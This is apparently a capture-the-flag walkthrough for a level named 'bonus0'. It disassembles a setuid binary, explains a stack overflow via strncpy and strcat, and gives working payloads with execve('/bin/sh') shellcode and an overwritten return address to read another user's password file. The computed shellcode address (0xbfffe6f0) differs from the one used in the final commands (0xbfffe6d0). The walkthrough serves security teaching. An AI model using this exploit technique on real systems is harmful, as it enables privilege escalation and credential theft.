# Bonus 0


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.c) <<

<br>


## TL;DR:

```bash
(python -c 'print "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80"'; python -c 'print "AAAAAAAAA\xd0\xe6\xff\xbfBBBBBBB"'; python -c 'print "cat /home/user/bonus1/.pass"') | ./bonus0 | tail -n 1
```

And inside the program:
```bash

```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> total 17
> dr-xr-x---+ 1 bonus0 bonus0   80 Mar  6  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 bonus0 bonus0  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 bonus0 bonus0 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 bonus1 users  5566 Mar  6  2016 bonus0
> -rw-r--r--+ 1 bonus0 bonus0   65 Sep 23  2015 .pass
> -rw-r--r--  1 bonus0 bonus0  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `bonus0` binary:
```bash
gdb -q ./bonus0
info function
```

> ```asm
> 0x08048334  _init
> 0x08048380  read
> 0x08048380  read@plt
> 0x08048390  strcat
> 0x08048390  strcat@plt
> 0x080483a0  strcpy
> 0x080483a0  strcpy@plt
> 0x080483b0  puts
> 0x080483b0  puts@plt
> 0x080483c0  __gmon_start__
> 0x080483c0  __gmon_start__@plt
> 0x080483d0  strchr
> 0x080483d0  strchr@plt
> 0x080483e0  __libc_start_main
> 0x080483e0  __libc_start_main@plt
> 0x080483f0  strncpy
> 0x080483f0  strncpy@plt
> 0x08048400  _start
> 0x08048430  __do_global_dtors_aux
> 0x08048490  frame_dummy
> 0x080484b4  p
> 0x0804851e  pp
> 0x080485a4  main
> 0x080485d0  __libc_csu_init
> 0x08048640  __libc_csu_fini
> 0x08048642  __i686.get_pc_thunk.bx
> 0x08048650  __do_global_ctors_aux
> 0x0804867c  _fini
> ```
> The interesting functions are `main`, `p`, and `pp`. The rest are standard library functions.

#### Step 3:


- Let's disassemble those functions:

```bash
set pagination off
disas p
disas pp
disas main
```

> ```asm
> Dump of assembler code for function p:
>     0x080484b4 <+0>:     push   %ebp
>     0x080484b5 <+1>:     mov    %esp,%ebp
>     0x080484b7 <+3>:     sub    $0x1018,%esp              ; 0x1008 bytes for buf + alignment/args
>     0x080484bd <+9>:     mov    0xc(%ebp),%eax            ; %eax = arg2 (prompt)
>     0x080484c0 <+12>:    mov    %eax,(%esp)               ; arg1 = prompt
>     0x080484c3 <+15>:    call   0x80483b0 <puts@plt>      ; puts(prompt)
>     0x080484c8 <+20>:    movl   $0x1000,0x8(%esp)         ; arg3 = 0x1000 (4096 bytes)
>     0x080484d0 <+28>:    lea    -0x1008(%ebp),%eax        ; %eax = &buf[0] (at ebp - 0x1008)
>     0x080484d6 <+34>:    mov    %eax,0x4(%esp)            ; arg2 = buf
>     0x080484da <+38>:    movl   $0x0,(%esp)               ; arg1 = 0 (stdin)
>     0x080484e1 <+45>:    call   0x8048380 <read@plt>      ; read(0, buf, 0x1000)
>     0x080484e6 <+50>:    movl   $0xa,0x4(%esp)            ; arg2 = '\n' (0x0a)
>     0x080484ee <+58>:    lea    -0x1008(%ebp),%eax        ; %eax = buf
>     0x080484f4 <+64>:    mov    %eax,(%esp)               ; arg1 = buf
>     0x080484f7 <+67>:    call   0x80483d0 <strchr@plt>    ; strchr(buf, '\n') -> %eax
>     0x080484fc <+72>:    movb   $0x0,(%eax)               ; *newline_ptr = '\0' (strip trailing '\n')
>     0x080484ff <+75>:    lea    -0x1008(%ebp),%eax        ; %eax = buf
>     0x08048505 <+81>:    movl   $0x14,0x8(%esp)           ; arg3 = 0x14 (20 bytes max)
>     0x0804850d <+89>:    mov    %eax,0x4(%esp)            ; arg2 = buf
>     0x08048511 <+93>:    mov    0x8(%ebp),%eax            ; %eax = arg1 (dest)
>     0x08048514 <+96>:    mov    %eax,(%esp)               ; arg1 = dest
>     0x08048517 <+99>:    call   0x80483f0 <strncpy@plt>   ; strncpy(dest, buf, 0x14)
>     0x0804851c <+104>:   leave  
>     0x0804851d <+105>:   ret    
> End of assembler dump.
> ```
> Contains a `char buf[4096]`.
> 
> `read(stdin, buf, 4096)`, then `buf.replaceFirst('\n', '\0')`, then `strncpy(dest, buf, 20)`.
>
> The `buf` is allocated on the stack: it's peristent across calls, but it is impossible to overflow it.

> ```asm
> Dump of assembler code for function pp:
>     0x0804851e <+0>:     push   %ebp
>     0x0804851f <+1>:     mov    %esp,%ebp
>     0x08048521 <+3>:     push   %edi
>     0x08048522 <+4>:     push   %ebx
>     0x08048523 <+5>:     sub    $0x50,%esp                ; allocate 80 bytes on stack
>     0x08048526 <+8>:     movl   $0x80486a0,0x4(%esp)      ; arg2 = " - " (0x80486a0)
>     0x0804852e <+16>:    lea    -0x30(%ebp),%eax          ; %eax = &part1 (ebp - 0x30, 0x14 bytes to -0x1c)
>     0x08048531 <+19>:    mov    %eax,(%esp)               ; arg1 = part1
>     0x08048534 <+22>:    call   0x80484b4 <p>             ; p(part1, " - ")
>     0x08048539 <+27>:    movl   $0x80486a0,0x4(%esp)      ; arg2 = " - " (0x80486a0)
>     0x08048541 <+35>:    lea    -0x1c(%ebp),%eax          ; %eax = &part2 (ebp - 0x1c, 0x14 bytes to -0x08)
>     0x08048544 <+38>:    mov    %eax,(%esp)               ; arg1 = part2
>     0x08048547 <+41>:    call   0x80484b4 <p>             ; p(part2, " - ")
>     0x0804854c <+46>:    lea    -0x30(%ebp),%eax          ; %eax = part1
>     0x0804854f <+49>:    mov    %eax,0x4(%esp)            ; arg2 = part1
>     0x08048553 <+53>:    mov    0x8(%ebp),%eax            ; %eax = arg1 (out buffer)
>     0x08048556 <+56>:    mov    %eax,(%esp)               ; arg1 = out
>     0x08048559 <+59>:    call   0x80483a0 <strcpy@plt>    ; strcpy(out, part1)
>     0x0804855e <+64>:    mov    $0x80486a4,%ebx           ; %ebx = 0x80486a4 (" ", bytes 0x20, 0x00)
>     0x08048563 <+69>:    mov    0x8(%ebp),%eax            ; %eax = out
>     0x08048566 <+72>:    movl   $0xffffffff,-0x3c(%ebp)   ; max scan count = -1
>     0x0804856d <+79>:    mov    %eax,%edx                 ; %edx = out
>     0x0804856f <+81>:    mov    $0x0,%eax                 ; search byte = '\0'
>     0x08048574 <+86>:    mov    -0x3c(%ebp),%ecx
>     0x08048577 <+89>:    mov    %edx,%edi                 ; %edi = out
>     0x08048579 <+91>:    repnz scas %es:(%edi),%al        ; find '\0' in out
>     0x0804857b <+93>:    mov    %ecx,%eax
>     0x0804857d <+95>:    not    %eax
>     0x0804857f <+97>:    sub    $0x1,%eax                 ; %eax = equivalent strlen(out)
>     0x08048582 <+100>:   add    0x8(%ebp),%eax            ; %eax = out + equivalent strlen(out)
>     0x08048585 <+103>:   movzwl (%ebx),%edx               ; load 2 bytes from 0x80486a4: 0x0020 (' ' + '\0')
>     0x08048588 <+106>:   mov    %dx,(%eax)                ; append " " (space + NUL) at end of out
>     0x0804858b <+109>:   lea    -0x1c(%ebp),%eax          ; %eax = part2
>     0x0804858e <+112>:   mov    %eax,0x4(%esp)            ; arg2 = part2
>     0x08048592 <+116>:   mov    0x8(%ebp),%eax            ; %eax = out
>     0x08048595 <+119>:   mov    %eax,(%esp)               ; arg1 = out
>     0x08048598 <+122>:   call   0x8048390 <strcat@plt>    ; strcat(out, part2)
>     0x0804859d <+127>:   add    $0x50,%esp
>     0x080485a0 <+130>:   pop    %ebx
>     0x080485a1 <+131>:   pop    %edi
>     0x080485a2 <+132>:   pop    %ebp
>     0x080485a3 <+133>:   ret    
> End of assembler dump.
> ```
> Contains two `char part1[20]` and `char part2[20]` buffers.
>
> 1. `p(part1, " - "); p(part2, " - ")`
> 2. `strcpy(out, part1)` (vulnerable if part1 is not null-terminated, so if it's 20 characters long, but not exploitable because `part1` will always be shorter thant the `out` buffer: 20 < 42, so we cannot control what happens past the overflow)
> 3. `out[strlen(out)] = ' '; out[strlen(out) + 1] = '\0'`
> 4. `strcat(out, part2)` (vulnerable if part2 is not null-terminated, so if it's 20 characters long, and possibly exploitable this time)

> ```asm
> Dump of assembler code for function main:
>     0x080485a4 <+0>:     push   %ebp
>     0x080485a5 <+1>:     mov    %esp,%ebp
>     0x080485a7 <+3>:     and    $0xfffffff0,%esp          ; align stack to 16 bytes
>     0x080485aa <+6>:     sub    $0x40,%esp                ; allocate 64 bytes on stack
>     0x080485ad <+9>:     lea    0x16(%esp),%eax           ; %eax = &buf[0] (at esp + 0x16)
>     0x080485b1 <+13>:    mov    %eax,(%esp)               ; arg1 = buf
>     0x080485b4 <+16>:    call   0x804851e <pp>            ; pp(buf)
>     0x080485b9 <+21>:    lea    0x16(%esp),%eax           ; %eax = buf
>     0x080485bd <+25>:    mov    %eax,(%esp)               ; arg1 = buf
>     0x080485c0 <+28>:    call   0x80483b0 <puts@plt>      ; puts(buf)
>     0x080485c5 <+33>:    mov    $0x0,%eax                 ; return 0
>     0x080485ca <+38>:    leave  
>     0x080485cb <+39>:    ret    
> End of assembler dump.
> ```
> Contains a `char buf[42]`.
>
> `pp(buf)` then `puts(buf)`.


#### Step 4:

- If we try to exploit the `strcat` of `pp`:
```bash
gdb -q ./bonus0
run
```
> ```
>  - 
> ```
```
01234567890123456789
```
> ```
>  - 
> ```
```
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag
```
> ```
> Program received signal SIGSEGV, Segmentation fault.
> 0x41336141 in ?? ()
> ```
> It corresponds to an offset of `9`.


#### Step 5:

- We know that the 1st payload should be at least 20 bytes without `\n` (`\x0a`) long, whatever it is, to make `part1` not null-terminated.
- We also know that at the 10th byte, we can overwrite the return address of `pp` with a value of our choice.
- We know that we have a big space of 4096 bytes to work around, but:
	- The input should never be longer than 4096 bytes, otherwise, it's a segfault;
	- Either [a] the shellcode should not contain any `\n` (`\x0a`) or [b] a `\n` should be somewhere before it.

With all that in mind, the payloads should look like this:
```bash
Payload 1 (149 bytes): <128-bytes> <shellcode>
Payload 2 (20 bytes): <9-bytes> <shellcode_address> <7-bytes>
```
> Here, 128 bytes is completely arbitrary, it can be any number of bytes between ~64 and 4096 - 21 = 4075 bytes. The shellcode can be anywhere in the first payload, as long as we know its address to put it in the second payload.

To find the address of the shellcode, we can use `gdb` to find it:
```bash
gdb -q bonus0
b p+34
run
x $eax
```
> We find `0xbfffe670`..


#### Step 6:


- The shellcode to execute `/bin/sh` on 21 bytes is:
```
\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80
```

- The address of the shellcode is `0xbfffe670` (the buffer) + 128 bytes (the offset of the shellcode in the buffer) = `0xbfffe6f0`:
```
\xf0\xe6\xff\xbf
```

- Here is the final payloads to get the flag:
```
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80
```
```
AAAAAAAAA\xf0\xe6\xff\xbfBBBBBBB
```

---

For an obscure reason, it seems not to be working with `echo -e` or `printf`, but it works with `python -c`, even though the payloads are exactly the same. So here is the final command to get the flag:

```bash
(python -c 'print "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80"'; python -c 'print "AAAAAAAAA\xd0\xe6\xff\xbfBBBBBBB"'; cat) | ./bonus0
```

> Not working commands even though it should be the exact same...:
>
> ```bash
> (echo -e 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80'; echo -e 'AAAAAAAAA\xd0\xe6\xff\xbfBBBBBBB'; cat) | ./bonus0
> ```
> 
> ```bash
> (printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x31\xc9\xf7\xe1\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xb0\x0b\xcd\x80\n'; printf 'AAAAAAAAA\xd0\xe6\xff\xbfBBBBBBB\n'; cat) | ./bonus0
> ```


#### Step 7:

- Let's see the flag:
```bash
cat /home/user/bonus1/.pass
```


<br>

[[<<]](/level9/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; [[>>]](/bonus1/walkthrough.md)
